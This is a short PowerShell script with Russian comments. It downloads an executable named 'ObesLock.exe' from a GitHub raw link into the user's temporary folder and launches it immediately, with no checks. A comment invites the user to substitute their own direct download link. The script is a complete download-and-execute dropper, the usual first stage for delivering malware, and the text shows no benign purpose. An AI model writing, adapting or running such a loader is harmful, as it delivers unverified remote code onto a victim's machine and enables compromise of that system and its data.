# Указываем, куда сохранить exe (во временную папку)
$path = "$env:TEMP\ObesLock.exe"

# Скачиваем exe (подставь свою прямую ссылку на скачивание EXE)
Invoke-WebRequest -Uri "https://github.com/krast774/euxdjprof/raw/refs/heads/main/ObesLock.exe" -OutFile $path

# Запускаем скачанный exe
Start-Process -FilePath $path